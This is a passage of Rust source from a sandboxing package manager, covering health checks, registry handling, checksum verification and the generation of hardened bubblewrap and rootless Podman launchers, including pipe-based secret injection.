                "Tier 1: native overlay (SELinux Enforcing intact)".to_string()
            }
            PodmanStorageBackend::FuseOverlayFs => {
                "Tier 2: fuse-overlayfs fallback (SELinux Enforcing intact)".to_string()
            }
            PodmanStorageBackend::LiveIsoVfs => format!(
                "Tier 3: Live ISO bounded /tmp VFS fallback ({}; SELinux Enforcing preserved, zero label=disable)",
                live_iso_vfs_root().display()
            ),
            PodmanStorageBackend::Unavailable => {
                "OCI_STORAGE_UNAVAILABLE: no SELinux-enforcing rootless Podman storage backend available (Native Strategy A bwrap remains ready)".to_string()
            }
        },
    });

    let live_oci_ok = !is_live || mem_mib >= LIVE_ISO_MIN_RAM_MIB_FOR_OCI;
    checks.push(DoctorCheck {
        name: "live_iso_ram_budget".to_string(),
        ok: live_oci_ok,
        detail: if is_live {
            format!(
                "Live ISO active (MemAvailable={} MiB; Arch OCI guard requires >= {} MiB unless --allow-live-ram)",
                mem_mib, LIVE_ISO_MIN_RAM_MIB_FOR_OCI
            )
        } else {
            format!("Installed OS (MemAvailable={} MiB)", mem_mib)
        },
    });

    let comp_cache = crate::build_intel::CompilerCacheStatus::detect(paths, false);
    for (name, bin, present) in [
        ("rpmbuild_optional", "/usr/bin/rpmbuild", Path::new("/usr/bin/rpmbuild").is_file()),
        ("rpmlint_optional", "/usr/bin/rpmlint", Path::new("/usr/bin/rpmlint").is_file()),
        ("mock_optional", "/usr/bin/mock", Path::new("/usr/bin/mock").is_file()),
        ("ccache_optional", "/usr/bin/ccache", comp_cache.ccache_available),
        ("sccache_optional", "/usr/bin/sccache", comp_cache.sccache_available),
    ] {
        checks.push(DoctorCheck {
            name: name.to_string(),
            ok: present,
            detail: if present {
                format!("{bin} ready (Build Intelligence / RPM verification enabled)")
            } else {
                format!("{bin} not installed (optional for Portadora Build Intelligence / `build-rpm`)")
            },
        });
    }

    let budget = crate::build_intel::BuildResourceBudget::detect(1);
    checks.push(DoctorCheck {
        name: "build_intelligence_budget".to_string(),
        ok: true,
        detail: format!(
            "jobs={} (host_cpus={}, cgroup_quota={:?}, avail_mem={} MiB, oci_cpus={}, oci_mem={} MiB)",
            budget.parallel_jobs,
            budget.host_cpus,
            budget.cgroup_cpu_quota_cores,
            budget.effective_avail_mem_mib,
            budget.oci_cpus,
            budget.oci_memory_mb
        ),
    });

    let overall_ok = checks
        .iter()
        .filter(|c| matches!(c.name.as_str(), "bwrap" | "curl" | "gzip" | "user_namespaces"))
        .all(|c| c.ok);

    DoctorReport {
        overall_ok,
        is_live_iso: is_live,
        mem_available_mib: mem_mib,
        root_dir: paths.root_dir.display().to_string(),
        podman_storage_backend: backend.as_str().to_string(),
        checks,
    }
}

/// Acquires a blocking exclusive advisory lock (`flock(LOCK_EX)`) on `.registry.lock`
/// so concurrent CLI/GUI installs, rollbacks, and removals never race on `registry.json` or `staging`/`current`.
fn acquire_registry_lock(lock_path: &Path) -> Result<fs::File> {
    let file = open_lock(lock_path)?;
    file.lock()
        .with_context(|| format!("failed to acquire exclusive lock on {}", lock_path.display()))?;
    Ok(file)
}

pub fn load_registry(paths: &PortadoraPaths) -> Result<PortadoraRegistry> {
    if !paths.registry_path.exists() {
        return Ok(PortadoraRegistry {
            schema_version: 2,
            packages: BTreeMap::new(),
        });
    }
    if fs::symlink_metadata(&paths.registry_path)?
        .file_type()
        .is_symlink()
    {
        bail!("Refusing to read symlinked registry.json");
    }
    let raw = fs::read_to_string(&paths.registry_path)?;
    let mut reg: PortadoraRegistry = serde_json::from_str(&raw)?;
    if reg.schema_version < 2 {
        reg.schema_version = 2;
    }
    Ok(reg)
}

pub fn save_registry(paths: &PortadoraPaths, reg: &PortadoraRegistry) -> Result<()> {
    paths.ensure_dirs()?;
    if paths.registry_path.exists()
        && fs::symlink_metadata(&paths.registry_path)?
            .file_type()
            .is_symlink()
    {
        bail!("Refusing to overwrite symlinked registry.json");
    }
    let payload = serde_json::to_vec_pretty(reg)?;
    atomic_write(&paths.registry_path, &payload)?;
    Ok(())
}

pub fn save_permission_manifest(path: &Path, manifest: &AppPermissionManifest) -> Result<()> {
    manifest.validate().map_err(|e| anyhow::anyhow!(e))?;
    if path.exists() && fs::symlink_metadata(path)?.file_type().is_symlink() {
        bail!("Refusing to overwrite symlinked permissions.toml");
    }
    let text = toml::to_string_pretty(manifest)?;
    atomic_write(path, text.as_bytes())?;
    Ok(())
}

pub fn load_permission_manifest(path: &Path) -> Result<AppPermissionManifest> {
    if fs::symlink_metadata(path)?.file_type().is_symlink() {
        bail!("Refusing to read symlinked permissions.toml");
    }
    let raw = fs::read_to_string(path)?;
    let manifest: AppPermissionManifest = toml::from_str(&raw)
        .with_context(|| format!("failed to parse {}", path.display()))?;
    manifest.validate().map_err(|e| anyhow::anyhow!(e))?;
    Ok(manifest)
}

/// Verifies a downloaded or local source file against the expected checksum (fail-closed).
pub fn verify_source_checksum(path: &Path, kind: ChecksumKind, expected: &str) -> Result<String> {
    let expected_lower = expected.trim().to_ascii_lowercase();
    let actual = match kind {
        ChecksumKind::Sha256 => sha256_file(path)?,
        ChecksumKind::Sha512 => run_hash_tool("/usr/bin/sha512sum", path)?,
        ChecksumKind::Blake2b => run_hash_tool("/usr/bin/b2sum", path)?,
        ChecksumKind::Sha1 | ChecksumKind::Md5 => {
            bail!("Refused weak checksum algorithm ({kind:?}) during verified install");
        }
        ChecksumKind::Skip | ChecksumKind::Missing => {
            bail!("Refused unverified source (checksum={kind:?}) during install");
        }
    };
    if actual != expected_lower {
        bail!(
            "Checksum mismatch ({kind:?}) for {}: expected {expected_lower}, got {actual}",
            path.display()
        );
    }
    Ok(actual)
}

fn run_hash_tool(tool: &str, path: &Path) -> Result<String> {
    let out = Command::new(tool)
        .arg("--")
        .arg(path)
        .output()
        .with_context(|| format!("failed to run {tool}"))?;
    if !out.status.success() {
        bail!("{tool} failed on {}", path.display());
    }
    let text = String::from_utf8_lossy(&out.stdout);
    let digest = text
        .split_whitespace()
        .next()
        .ok_or_else(|| anyhow::anyhow!("{tool} returned empty output"))?;
    Ok(digest.trim().to_ascii_lowercase())
}

fn shell_single_quote(s: &str) -> String {
    format!("'{}'", s.replace('\'', "'\\''"))
}

fn collect_safe_dri_render_nodes(dri_dir: &Path) -> Vec<PathBuf> {
    let mut out = Vec::new();
    if let Ok(rd) = fs::read_dir(dri_dir) {
        for ent in rd.flatten() {
            let name = ent.file_name();
            let ns = name.to_string_lossy();
            // Bind ONLY `/dev/dri/renderD*` render nodes (NEVER privileged `/dev/dri/card*` KMS nodes)
            if ns.starts_with("renderD") {
                out.push(ent.path());
            }
        }
    }
    out.sort();
    out
}

fn is_safe_locale_str(s: &str) -> bool {
    !s.is_empty()
        && s.len() <= 64
        && s.bytes()
            .all(|b| b.is_ascii_alphanumeric() || matches!(b, b'_' | b'-' | b'.' | b'@'))
}

/// Generates a capability-enforced hardened rootless `bwrap` launcher wrapper:
/// - ALWAYS starts with `--clearenv` (zero default inheritance of `GITHUB_TOKEN`, `AWS_*`, `SSH_AUTH_SOCK`, `LD_*`, D-Bus).
/// - Enforces `--unshare-net` when `manifest.permissions.network == false`.
/// - Binds ONLY `/dev/dri/renderD*` render nodes (never privileged `/dev/dri/card*` KMS nodes) when `manifest.permissions.gpu == true`.
/// - Binds Wayland / PipeWire / X11 sockets strictly per `permissions.toml`.
pub fn generate_bwrap_wrapper_script(
    pkgname: &str,
    target_bin: &Path,
    app_root: &Path,
    data_dir: &Path,
    manifest: &AppPermissionManifest,
) -> Result<String> {
    validate_pkg_name(pkgname).map_err(|e| anyhow::anyhow!(e))?;
    manifest.validate().map_err(|e| anyhow::anyhow!(e))?;
    let bin_q = shell_single_quote(&target_bin.display().to_string());
    let root_q = shell_single_quote(&app_root.display().to_string());
    let home_q = shell_single_quote(&data_dir.join("home").display().to_string());
    let cfg_q = shell_single_quote(&data_dir.join("config").display().to_string());
    let share_q = shell_single_quote(&data_dir.join("share").display().to_string());
    let cache_q = shell_single_quote(&data_dir.join("cache").display().to_string());

    let net_block = if manifest.permissions.network {
        r#"  --ro-bind-try /etc/resolv.conf /etc/resolv.conf
  --ro-bind-try /etc/hosts /etc/hosts
  --ro-bind-try /etc/nsswitch.conf /etc/nsswitch.conf"#
    } else {
        "  --unshare-net"
    };

    let fs_block = if manifest.permissions.filesystem == "none" {
        "  --tmpfs /home/portadora"
    } else {
        r#"  --bind "$DATA_HOME" /home/portadora
  --bind "$DATA_CFG" /home/portadora/.config
  --bind "$DATA_SHARE" /home/portadora/.local/share
  --bind "$DATA_CACHE" /home/portadora/.cache"#
    };

    let gpu_block = if manifest.permissions.gpu {
        r#"if [ -d /dev/dri ]; then
  BWRAP_ARGS+=(--dir /dev/dri)
  for devnode in /dev/dri/renderD*; do
    if [ -e "$devnode" ]; then
      BWRAP_ARGS+=(--dev-bind "$devnode" "$devnode")
    fi
  done
fi"#
    } else {
        "# GPU access disabled by permissions.toml (gpu = false)"
    };

    let wayland_block = if manifest.permissions.wayland {
        r#"if [[ "${XDG_RUNTIME_DIR:-}" = /* ]] && [[ "${XDG_RUNTIME_DIR}" != *,* ]] && [[ "${WAYLAND_DISPLAY:-}" =~ ^[A-Za-z0-9._-]{1,128}$ ]] && [ "${WAYLAND_DISPLAY}" != "." ] && [ "${WAYLAND_DISPLAY}" != ".." ] && [ -S "${XDG_RUNTIME_DIR}/${WAYLAND_DISPLAY}" ] && [ ! -L "${XDG_RUNTIME_DIR}/${WAYLAND_DISPLAY}" ]; then
  BWRAP_ARGS+=(
    --dir /run/user/portadora
    --bind "${XDG_RUNTIME_DIR}/${WAYLAND_DISPLAY}" "/run/user/portadora/${WAYLAND_DISPLAY}"
    --setenv XDG_RUNTIME_DIR /run/user/portadora
    --setenv WAYLAND_DISPLAY "${WAYLAND_DISPLAY}"
    --setenv GDK_BACKEND wayland
    --setenv MOZ_ENABLE_WAYLAND 1
    --setenv ELECTRON_OZONE_PLATFORM_HINT auto
  )
fi"#
    } else {
        "# Wayland access disabled by permissions.toml (wayland = false)"
    };

    let pipewire_block = if manifest.permissions.pipewire {
        r#"if [[ "${XDG_RUNTIME_DIR:-}" = /* ]] && [[ "${XDG_RUNTIME_DIR}" != *,* ]] && [ -S "${XDG_RUNTIME_DIR}/pipewire-0" ] && [ ! -L "${XDG_RUNTIME_DIR}/pipewire-0" ]; then
  BWRAP_ARGS+=(
    --dir /run/user/portadora
    --bind "${XDG_RUNTIME_DIR}/pipewire-0" /run/user/portadora/pipewire-0
    --setenv XDG_RUNTIME_DIR /run/user/portadora
  )
fi"#
    } else {
        "# PipeWire access disabled by permissions.toml (pipewire = false)"
    };

    let x11_block = if manifest.permissions.x11 {
        r#"if [ -n "${DISPLAY:-}" ] && [ -d /tmp/.X11-unix ]; then
  BWRAP_ARGS+=(--ro-bind /tmp/.X11-unix /tmp/.X11-unix --setenv DISPLAY "${DISPLAY}")
fi"#
    } else {
        "# X11 access disabled by permissions.toml (x11 = false)"
    };

    let profile_label = format!("{:?}", manifest.application.profile);

    Ok(format!(
        r#"#!/bin/bash
# Generated by Portadora CIL (Blaze SolarEvolution 5.12.9) — Capability-Enforced Rootless Launcher
# Threat Profile: {profile_label} (network={}, gpu={}, wayland={}, pipewire={}, x11={}, fs={})
set -euo pipefail
APP_ROOT={root_q}
DATA_HOME={home_q}
DATA_CFG={cfg_q}
DATA_SHARE={share_q}
DATA_CACHE={cache_q}
TARGET_BIN={bin_q}
mkdir -p "$DATA_HOME" "$DATA_CFG" "$DATA_SHARE" "$DATA_CACHE"

SAFE_TERM="${{TERM:-xterm-256color}}"
BWRAP_ARGS=(
  --clearenv
  --unshare-pid
  --unshare-ipc
  --unshare-uts
  --unshare-cgroup-try
  --die-with-parent
  --new-session
  --ro-bind /usr /usr
  --symlink usr/lib /lib
  --symlink usr/lib64 /lib64
  --symlink usr/bin /bin
  --symlink usr/sbin /sbin
  --ro-bind-try /etc/alternatives /etc/alternatives
  --ro-bind-try /etc/ld.so.cache /etc/ld.so.cache
  --ro-bind-try /etc/ssl /etc/ssl
  --ro-bind-try /etc/pki /etc/pki
  --ro-bind-try /etc/ca-certificates /etc/ca-certificates
  --ro-bind-try /etc/fonts /etc/fonts
  --ro-bind-try /etc/localtime /etc/localtime
{net_block}
  --proc /proc
  --dev /dev
  --tmpfs /tmp
  --tmpfs /run
  --ro-bind "$APP_ROOT" "$APP_ROOT"
{fs_block}
  --setenv HOME /home/portadora
  --setenv XDG_CONFIG_HOME /home/portadora/.config
  --setenv XDG_DATA_HOME /home/portadora/.local/share
  --setenv XDG_CACHE_HOME /home/portadora/.cache
  --setenv PATH /usr/local/bin:/usr/bin:/bin
  --setenv TERM "$SAFE_TERM"
)

if [[ "${{LANG:-}}" =~ ^[A-Za-z0-9._@-]{{1,64}}$ ]]; then
  BWRAP_ARGS+=(--setenv LANG "${{LANG}}")
fi
if [[ "${{LC_ALL:-}}" =~ ^[A-Za-z0-9._@-]{{1,64}}$ ]]; then
  BWRAP_ARGS+=(--setenv LC_ALL "${{LC_ALL}}")
fi

{gpu_block}
{wayland_block}
{pipewire_block}
{x11_block}

exec /usr/bin/bwrap "${{BWRAP_ARGS[@]}}" -- "$TARGET_BIN" "$@"
"#,
        manifest.permissions.network,
        manifest.permissions.gpu,
        manifest.permissions.wayland,
        manifest.permissions.pipewire,
        manifest.permissions.x11,
        manifest.permissions.filesystem,
    ))
}

/// Generates a capability-enforced SELinux-compliant rootless `podman` Arch OCI launcher.
/// Strictly preserves SELinux Enforcing across EVERY backend (NEVER emits `--security-opt label=disable`).
pub fn generate_arch_oci_wrapper_script(
    pkgname: &str,
    image_tag: &str,
    exec_cmd: &str,
    sandbox_home: &Path,
    manifest: &AppPermissionManifest,
    backend: PodmanStorageBackend,
) -> Result<String> {
    validate_pkg_name(pkgname).map_err(|e| anyhow::anyhow!(e))?;
    manifest.validate().map_err(|e| anyhow::anyhow!(e))?;
    if backend == PodmanStorageBackend::Unavailable {
        bail!("OCI_STORAGE_UNAVAILABLE: cannot generate Arch OCI launcher without a SELinux-enforcing Podman storage backend");
    }
    let home_q = shell_single_quote(&sandbox_home.display().to_string());
    let img_q = shell_single_quote(image_tag);
    let cmd_q = shell_single_quote(exec_cmd);

    let vfs_root = live_iso_vfs_root();
    let vfs_runroot = live_iso_vfs_runroot();
    let storage_prefix = match backend {
        PodmanStorageBackend::NativeOverlay => String::new(),
        PodmanStorageBackend::FuseOverlayFs => {
            "  --storage-driver=overlay\n  --storage-opt overlay.mount_program=/usr/bin/fuse-overlayfs\n".to_string()
        }
        PodmanStorageBackend::LiveIsoVfs => format!(
            "  --root {}\n  --runroot {}\n  --storage-driver=vfs\n",
            shell_single_quote(&vfs_root.display().to_string()),
            shell_single_quote(&vfs_runroot.display().to_string()),
        ),
        PodmanStorageBackend::Unavailable => unreachable!("checked above"),
    };

    let tmpdir_line = if backend == PodmanStorageBackend::LiveIsoVfs {
        format!(
            "export TMPDIR=/tmp\nfor _d in {} {}; do\n  if [ -e \"$_d\" ] || [ -L \"$_d\" ]; then\n    if [ -L \"$_d\" ] || [ ! -d \"$_d\" ] || [ ! -O \"$_d\" ]; then\n      echo \"Portadora error: unsafe Live ISO temporary directory $_d\" >&2; exit 1\n    fi\n    chmod 0700 \"$_d\"\n  else\n    mkdir -m 0700 \"$_d\"\n  fi\ndone\n",
            shell_single_quote(&vfs_root.display().to_string()),
            shell_single_quote(&vfs_runroot.display().to_string()),
        )
    } else {
        String::new()
    };

    let net_opt = if manifest.permissions.network {
        ""
    } else {
        "  --network=none\n"
    };

    let fs_mount_opt = if manifest.permissions.filesystem == "none" {
        "  --tmpfs /home/portadora\n"
    } else {
        "  --mount \"type=bind,src=$SANDBOX_HOME,dst=/home/portadora,relabel=private\"\n"
    };

    let gpu_block = if manifest.permissions.gpu {
        r#"if [ -d /dev/dri ]; then
  for devnode in /dev/dri/renderD*; do
    if [ -e "$devnode" ]; then
      PODMAN_ARGS+=(--device "$devnode:$devnode")
    fi
  done
fi"#
    } else {
        "# GPU access disabled by permissions.toml"
    };

    let wayland_block = if manifest.permissions.wayland {
        r#"if [[ "${XDG_RUNTIME_DIR:-}" = /* ]] && [[ "${XDG_RUNTIME_DIR}" != *,* ]] && [[ "${WAYLAND_DISPLAY:-}" =~ ^[A-Za-z0-9._-]{1,128}$ ]] && [ "${WAYLAND_DISPLAY}" != "." ] && [ "${WAYLAND_DISPLAY}" != ".." ] && [ -S "${XDG_RUNTIME_DIR}/${WAYLAND_DISPLAY}" ] && [ ! -L "${XDG_RUNTIME_DIR}/${WAYLAND_DISPLAY}" ]; then
  PODMAN_ARGS+=(
    --mount "type=bind,src=${XDG_RUNTIME_DIR}/${WAYLAND_DISPLAY},dst=/run/portadora/${WAYLAND_DISPLAY}"
    -e XDG_RUNTIME_DIR=/run/portadora
    -e "WAYLAND_DISPLAY=${WAYLAND_DISPLAY}"
  )
fi"#
    } else {
        "# Wayland access disabled by permissions.toml"
    };

    let pipewire_block = if manifest.permissions.pipewire {
        r#"if [[ "${XDG_RUNTIME_DIR:-}" = /* ]] && [[ "${XDG_RUNTIME_DIR}" != *,* ]] && [ -S "${XDG_RUNTIME_DIR}/pipewire-0" ] && [ ! -L "${XDG_RUNTIME_DIR}/pipewire-0" ]; then
  PODMAN_ARGS+=(
    --mount "type=bind,src=${XDG_RUNTIME_DIR}/pipewire-0,dst=/run/portadora/pipewire-0"
    -e XDG_RUNTIME_DIR=/run/portadora
  )
fi"#
    } else {
        "# PipeWire access disabled by permissions.toml"
    };

    let x11_block = if manifest.permissions.x11 {
        r#"if [ -n "${DISPLAY:-}" ] && [ -d /tmp/.X11-unix ]; then
  PODMAN_ARGS+=(--mount "type=bind,src=/tmp/.X11-unix,dst=/tmp/.X11-unix,readonly" -e "DISPLAY=${DISPLAY}")
fi"#
    } else {
        "# X11 access disabled by permissions.toml"
    };

    Ok(format!(
        r#"#!/bin/bash
# Generated by Portadora CIL (Blaze SolarEvolution 5.12.9) — Arch Fidelity Rootless OCI Launcher
# Storage Backend: {} (SELinux Enforcing preserved: true, label=disable forbidden)
set -euo pipefail
{tmpdir_line}SANDBOX_HOME={home_q}
mkdir -p "$SANDBOX_HOME/.config" "$SANDBOX_HOME/.local/share" "$SANDBOX_HOME/.cache"

PODMAN_GLOBAL=(
{storage_prefix})

PODMAN_ARGS=(
  run --rm -i
  --userns=keep-id
{net_opt}  --cap-drop=ALL
  --pids-limit={}
  --memory={}m
{fs_mount_opt}  -e HOME=/home/portadora
  -e XDG_CONFIG_HOME=/home/portadora/.config
  -e XDG_DATA_HOME=/home/portadora/.local/share
  -e XDG_CACHE_HOME=/home/portadora/.cache
  -e PATH=/usr/local/bin:/usr/bin:/bin
)

{gpu_block}
{wayland_block}
{pipewire_block}
{x11_block}

exec /usr/bin/podman ${{PODMAN_GLOBAL[@]+"${{PODMAN_GLOBAL[@]}}"}} "${{PODMAN_ARGS[@]}}" {img_q} {cmd_q} "$@"
"#,
        backend.as_str(),
        manifest.limits.processes,
        manifest.limits.memory_mb,
    ))
}

/// Runs an installed Portadora package with optional controlled per-invocation secret injection.
///
/// Security guarantees:
/// - Default execution inherits ZERO host secrets (`--clearenv`).
/// - `--inject-secret KEY` validates `KEY` against `validate_secret_env_name` (blocking `LD_*`, `PATH`, `HOME`, etc.),
///   reads `KEY` from caller's environment for this single run ONLY, and transfers `--setenv KEY VAL` to `bwrap`
///   over an anonymous kernel pipe via `--args <fd>` so the secret NEVER touches disk and NEVER appears in `/proc/<pid>/cmdline`.
/// - Any error message is sanitized via `redact_secret_values`.
pub fn run_installed_package(
    paths: &PortadoraPaths,
    pkgname: &str,
    inject_secret_keys: &[String],
    passthrough_args: &[String],
) -> Result<ExitStatus> {
    let clean = validate_pkg_name(pkgname).map_err(|e| anyhow::anyhow!(e))?;
    let reg = load_registry(paths)?;
    let rec = reg
        .packages
        .get(clean)
        .ok_or_else(|| anyhow::anyhow!("Package '{clean}' is not installed in Portadora"))?;

    if inject_secret_keys.is_empty() {
        let launcher = rec
            .launchers
            .first()
            .ok_or_else(|| anyhow::anyhow!("Package '{clean}' has no executable launcher"))?;
        let status = Command::new(launcher).args(passthrough_args).status()?;
        return Ok(status);
    }

    // Resolve and validate all requested per-invocation secrets into an RAII zeroizing guard
    let mut secret_pairs = SecretPairsGuard(Vec::with_capacity(inject_secret_keys.len()));
    for raw_key in inject_secret_keys {
        let key = validate_secret_env_name(raw_key).map_err(|e| anyhow::anyhow!(e))?;
        let mut val = std::env::var(key).map_err(|_| {
            anyhow::anyhow!(
                "Requested secret environment variable '{key}' is not set in caller environment"
            )
        })?;
        if val.contains('\0') {
            unsafe {
                zeroize_bytes(val.as_bytes_mut());
            }
            bail!("Secret value for '{key}' contains interior NUL byte");
        }
        secret_pairs.0.push((key.to_string(), val));
    }
    let secret_vals_ref: Vec<&str> = secret_pairs.0.iter().map(|(_, v)| v.as_str()).collect();

    // Principle #1 (No Silent Fallback): if permissions.toml is recorded, refuse corrupt/symlinked manifest!
    let manifest = match rec.permissions_manifest_path.as_deref() {
        Some(p) => load_permission_manifest(Path::new(p))
            .with_context(|| format!("Refusing launch: invalid or tampered permissions.toml for '{clean}'"))?,
        None => AppPermissionManifest::from_preset(clean, rec.threat_profile),
    };
    manifest.validate().map_err(|e| anyhow::anyhow!(e))?;

    match rec.strategy {
        InstallStrategy::NativeIsolated => {
            let app_dir = paths.apps_dir.join(clean);
            let data_dir = PathBuf::from(&rec.data_dir);
            let data_home = data_dir.join("home");
            let data_cfg = data_dir.join("config");
            let data_share = data_dir.join("share");
            let data_cache = data_dir.join("cache");
            fs::create_dir_all(&data_home)?;
            fs::create_dir_all(&data_cfg)?;
            fs::create_dir_all(&data_share)?;
            fs::create_dir_all(&data_cache)?;

            let target_bin = extract_target_bin_from_launcher(
                rec.launchers.first().map(Path::new),
            )
            .ok_or_else(|| anyhow::anyhow!("Unable to resolve target binary for '{clean}'"))?;

            // Create atomic O_CLOEXEC pipe; child clears O_CLOEXEC ONLY on read_fd right before exec.
            let mut pipe_fds = [-1i32; 2];
            if unsafe { libc::pipe2(pipe_fds.as_mut_ptr(), libc::O_CLOEXEC) } != 0 {
                bail!("Failed to create anonymous pipe for controlled secret injection");
            }
            let read_fd = pipe_fds[0];
            let write_fd = pipe_fds[1];

            let mut secret_blob = Vec::new();
            for (k, v) in &secret_pairs.0 {
                secret_blob.extend_from_slice(b"--setenv\0");
                secret_blob.extend_from_slice(k.as_bytes());
                secret_blob.push(0);
                secret_blob.extend_from_slice(v.as_bytes());
                secret_blob.push(0);
            }

            let mut cmd = Command::new("/usr/bin/bwrap");
            cmd.args([
                "--clearenv",
                "--unshare-pid",
                "--unshare-ipc",
                "--unshare-uts",
                "--unshare-cgroup-try",
                "--die-with-parent",
                "--new-session",
                "--ro-bind",
                "/usr",
                "/usr",
                "--symlink",
                "usr/lib",
                "/lib",
                "--symlink",
                "usr/lib64",
                "/lib64",
                "--symlink",
                "usr/bin",
                "/bin",
                "--symlink",
                "usr/sbin",
                "/sbin",
                "--ro-bind-try",
                "/etc/alternatives",
                "/etc/alternatives",
                "--ro-bind-try",
                "/etc/ld.so.cache",
                "/etc/ld.so.cache",
                "--ro-bind-try",
                "/etc/ssl",
                "/etc/ssl",
                "--ro-bind-try",
                "/etc/pki",
                "/etc/pki",
                "--ro-bind-try",
                "/etc/ca-certificates",
                "/etc/ca-certificates",
                "--ro-bind-try",
                "/etc/fonts",
                "/etc/fonts",
                "--ro-bind-try",
                "/etc/localtime",
                "/etc/localtime",
            ]);
            if manifest.permissions.network {
                cmd.args([
                    "--ro-bind-try",
                    "/etc/resolv.conf",
                    "/etc/resolv.conf",
                    "--ro-bind-try",
                    "/etc/hosts",
                    "/etc/hosts",
                    "--ro-bind-try",
                    "/etc/nsswitch.conf",
                    "/etc/nsswitch.conf",
                ]);
            } else {
                cmd.arg("--unshare-net");
            }
            cmd.args(["--proc", "/proc", "--dev", "/dev", "--tmpfs", "/tmp", "--tmpfs", "/run"]);
            cmd.arg("--ro-bind").arg(&app_dir).arg(&app_dir);
            if manifest.permissions.filesystem == "none" {
                cmd.args(["--tmpfs", "/home/portadora"]);
            } else {
                cmd.arg("--bind").arg(&data_home).arg("/home/portadora");
                cmd.arg("--bind").arg(&data_cfg).arg("/home/portadora/.config");
                cmd.arg("--bind").arg(&data_share).arg("/home/portadora/.local/share");
                cmd.arg("--bind").arg(&data_cache).arg("/home/portadora/.cache");
            }
            cmd.args([
                "--setenv",
                "HOME",
                "/home/portadora",
                "--setenv",
                "XDG_CONFIG_HOME",
                "/home/portadora/.config",
                "--setenv",
                "XDG_DATA_HOME",
                "/home/portadora/.local/share",
                "--setenv",
                "XDG_CACHE_HOME",
                "/home/portadora/.cache",
                "--setenv",
                "PATH",
                "/usr/local/bin:/usr/bin:/bin",
            ]);
            let term = std::env::var("TERM").unwrap_or_else(|_| "xterm-256color".to_string());
            cmd.args(["--setenv", "TERM", &term]);
            for loc_key in ["LANG", "LC_ALL"] {
                if let Ok(v) = std::env::var(loc_key) {
                    if is_safe_locale_str(&v) {
                        cmd.args(["--setenv", loc_key, &v]);
                    }
                }
            }
            if manifest.permissions.gpu && Path::new("/dev/dri").is_dir() {
                cmd.args(["--dir", "/dev/dri"]);
                for p in collect_safe_dri_render_nodes(Path::new("/dev/dri")) {
                    cmd.arg("--dev-bind").arg(&p).arg(&p);
                }
            }
            if manifest.permissions.wayland {
                if let (Ok(xrd), Ok(wd)) = (
                    std::env::var("XDG_RUNTIME_DIR"),
                    std::env::var("WAYLAND_DISPLAY"),
                ) {
                    if let Some((sock, safe_wd)) = resolve_safe_runtime_socket(&xrd, &wd) {
                        cmd.args([
                            "--dir",
                            "/run/user/portadora",
                            "--bind",
                            &sock.display().to_string(),
                            &format!("/run/user/portadora/{safe_wd}"),
                            "--setenv",
                            "XDG_RUNTIME_DIR",
                            "/run/user/portadora",
                            "--setenv",
                            "WAYLAND_DISPLAY",
                            &safe_wd,
                            "--setenv",
                            "GDK_BACKEND",
                            "wayland",
                            "--setenv",
                            "MOZ_ENABLE_WAYLAND",
                            "1",
                            "--setenv",
                            "ELECTRON_OZONE_PLATFORM_HINT",
                            "auto",
                        ]);
                    }
                }
            }
            if manifest.permissions.pipewire {
                if let Ok(xrd) = std::env::var("XDG_RUNTIME_DIR") {
                    if let Some((pw, _)) = resolve_safe_runtime_socket(&xrd, "pipewire-0") {
                        cmd.args([
                            "--dir",
                            "/run/user/portadora",
                            "--bind",
                            &pw.display().to_string(),
                            "/run/user/portadora/pipewire-0",
                            "--setenv",
                            "XDG_RUNTIME_DIR",
                            "/run/user/portadora",
                        ]);
                    }
                }
            }
            if manifest.permissions.x11 {
                if let Ok(disp) = std::env::var("DISPLAY") {
                    if !disp.is_empty() && Path::new("/tmp/.X11-unix").is_dir() {
                        cmd.args([
                            "--ro-bind",
                            "/tmp/.X11-unix",
                            "/tmp/.X11-unix",
                            "--setenv",
                            "DISPLAY",
                            &disp,
                        ]);
                    }
                }
            }

            // Inject validated per-invocation secrets via anonymous pipe FD (zero cmdline/disk exposure)
            cmd.args(["--args", &read_fd.to_string()]);
            cmd.arg("--").arg(&target_bin).args(passthrough_args);

            unsafe {
                cmd.pre_exec(move || {
                    let flags = libc::fcntl(read_fd, libc::F_GETFD);
                    if flags >= 0 {
                        libc::fcntl(read_fd, libc::F_SETFD, flags & !libc::FD_CLOEXEC);
                    }
                    Ok(())
                });
            }

            // Spawn `bwrap` FIRST, close parent `read_fd`, then feed `secret_blob` asynchronously
            // so payloads > 64 KiB (Linux pipe buffer) NEVER deadlock!
            match cmd.spawn() {
                Ok(mut child) => {
                    unsafe {
                        libc::close(read_fd);
                    }
                    let feeder = write_pipe_payload_async(write_fd, secret_blob);
                    let wait_res = child.wait();
                    let _ = feeder.join();
                    wait_res.map_err(|e| {
                        anyhow::anyhow!(
                            "Failed waiting for isolated app '{}': {}",
                            clean,
                            redact_secret_values(&e.to_string(), &secret_vals_ref)
                        )
                    })
                }
                Err(e) => {
                    unsafe {
                        libc::close(read_fd);
                        libc::close(write_fd);
                    }
                    zeroize_bytes(&mut secret_blob);
                    Err(anyhow::anyhow!(
                        "Failed to spawn isolated app '{}': {}",
                        clean,
                        redact_secret_values(&e.to_string(), &secret_vals_ref)
                    ))
                }
            }
        }
        InstallStrategy::ArchOciSandbox => {
            let image_tag = rec
                .oci_image
                .as_deref()
                .ok_or_else(|| anyhow::anyhow!("Missing OCI image tag for '{clean}'"))?;
            let backend = backend_from_record(rec);
            let exec_cmd = discover_oci_installed_binary_with_backend(image_tag, clean, backend)
                .ok_or_else(|| anyhow::anyhow!("Unable to resolve executable inside OCI image"))?;
            let mut cmd = Command::new("/usr/bin/podman");
            configure_podman_command(&mut cmd, backend)?;
            cmd.args([
                "run",
                "--rm",
                "-i",
                "--userns=keep-id",
                "--cap-drop=ALL",
                "--pids-limit",
                &manifest.limits.processes.to_string(),
                "--memory",
                &format!("{}m", manifest.limits.memory_mb),
            ]);
            if !manifest.permissions.network {
                cmd.arg("--network=none");
            }
            if manifest.permissions.filesystem == "none" {
                cmd.args(["--tmpfs", "/home/portadora"]);
            } else {
                cmd.arg("--mount").arg(format!(
                    "type=bind,src={},dst=/home/portadora,relabel=private",
                    rec.data_dir
                ));
            }
            cmd.args([
                "-e",
                "HOME=/home/portadora",
                "-e",
                "XDG_CONFIG_HOME=/home/portadora/.config",
                "-e",
                "XDG_DATA_HOME=/home/portadora/.local/share",
                "-e",
                "XDG_CACHE_HOME=/home/portadora/.cache",
                "-e",
                "PATH=/usr/local/bin:/usr/bin:/bin",
            ]);
            if manifest.permissions.gpu && Path::new("/dev/dri").is_dir() {
                if let Ok(rd) = fs::read_dir("/dev/dri") {
                    for ent in rd.flatten() {
